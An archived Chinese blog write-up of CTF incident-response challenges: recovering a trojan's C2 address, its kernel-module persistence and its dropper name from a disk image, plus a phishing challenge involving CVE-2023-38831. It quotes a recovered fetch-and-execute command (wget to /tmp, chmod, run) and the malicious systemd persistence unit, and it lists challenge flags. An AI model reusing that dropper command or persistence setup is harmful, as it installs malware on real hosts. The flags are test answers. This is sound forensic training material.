---
title: 玄机应急响应啊啊啊
author: Somokel
blog_name: 温婳霂
blog_url: https://somokel.github.io/
source_url: https://somokel.github.io/2025/07/06/%E2%80%9C%E7%8E%84%E6%9C%BA%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94%E5%95%8A%E5%95%8A%E5%95%8A%E2%80%9D
published_at: '2025-07-06'
archived_at: '2026-12-29'
category: 07-blueteam-defense
tags:
- WP
- 应急响应
summary: 第二届长城杯&CISCN半决赛-应急响应1、找出主机上木马回连的主控端服务器IP地址[不定时(3~5分钟)周期性]，并以flag{MD5}形式提交，其中MD5加密目标的原始字符串格式IP:port。用r-studio打开dd镜像发现桌面有一个被删除的1.txt
  wget –quiet http://mirror.unk...
license: 版权归原作者所有
content_hash: sha256:833ba827f8b701415456305a66890f4dcfae766277dd17e1f397a948ce89128f
---

> **原文标题**：玄机应急响应啊啊啊
> **作者 / 博客**：Somokel（[温婳霂](https://somokel.github.io/)）
> **原文链接**：<https://somokel.github.io/2025/07/06/%E2%80%9C%E7%8E%84%E6%9C%BA%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94%E5%95%8A%E5%95%8A%E5%95%8A%E2%80%9D>
> **发布日期**：2025-07-06 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### 第二届长城杯&CISCN半决赛-应急响应

##### 1、找出主机上木马回连的主控端服务器IP地址[不定时(3~5分钟)周期性]，并以flag{MD5}形式提交，其中MD5加密目标的原始字符串格式IP:port。

用r-studio打开dd镜像发现桌面有一个被删除的1.txt

> wget –quiet <http://mirror.unknownrepo.net/f/l/a/g/system_upgrade> -O /tmp/.system_upgrade && chmod +x /tmp/.system_upgrade && /tmp/.system_upgrade

于是去找这个.system_upgrade，找不到，再去看看.viminfo。可以得到”/etc/systemd/system/system-upgrade.service”。

![7869b222-5a04-4248-8fc2-d8812f5ecf81](./images/01.webp)

顺着这个路径摸过去，能看见

> [Unit]
>
> Description=system-upgrade
>
> After=multi-user.target
>
> [Service]
>
> Type=forking
>
> ExecStart=/sbin/insmod /lib/modules/5.4.0-84-generic/kernel/drivers/system/system-upgrade.ko
>
> [Install]
>
> WantedBy=multi-user.target

然后就能找到这个ko文件，把它恢复到本地后用ida打开，在第三个函数里能找到ip地址和三个端口，每个都试一下就能得到flag。

地址是：192.168.57.203:4948

flag{59110f555b5e5cd0a8713a447b082d63}

##### 2、找出主机上驻留的远控木马文件本体，计算该文件的MD5, 结果提交形式： flag{md5}

还是那个ko文件，在里面找到了一个名叫system-agentd的东西，

![image-20250707100758767](./images/02.webp)

ssh确认这东西存在，然后把这玩意儿下过来后md5sum一下就好了。

flag{bccad26b665ca175cd02aca2903d8b1e}

##### 3、找出主机上加载远控木马的持久化程序（下载者），其功能为下载并执行远控木马，计算该文件的MD5, 结果提交形式：flag{MD5}。

这个文件不就是那个ko吗。

flag{78edba7cbd107eb6e3d2f90f5eca734e}

##### 4、查找题目3中持久化程序（下载者）的植入痕迹，计算持久化程序植入时的原始名称MD5（仅计算文件名称字符串MD5），并提交对应flag{MD5}。

这不是1.txt里那个吗。

.system_upgrade

flag{9729aaace6c83b11b17b6bc3b340d00b}

##### 5、分析题目2中找到的远控木马，获取木马通信加密密钥, 结果提交形式：flag{通信加密密钥}。

呃，这不是逆向题吗。

老大我们看不懂逆向。

### 钓鱼事件应急

##### 1、攻击者通过钓鱼攻击拿下来目标主机，请给出攻击者钓鱼使用的漏洞编号，flag格式:flag{CVE-2019-13514}

rdp连上主机，在桌面发现一个漏洞通报的压缩包，传过来发到云沙箱里就可以看见漏洞编号。

![image-20250713165856380](./images/03.webp)

flag{CVE-2023-38831}
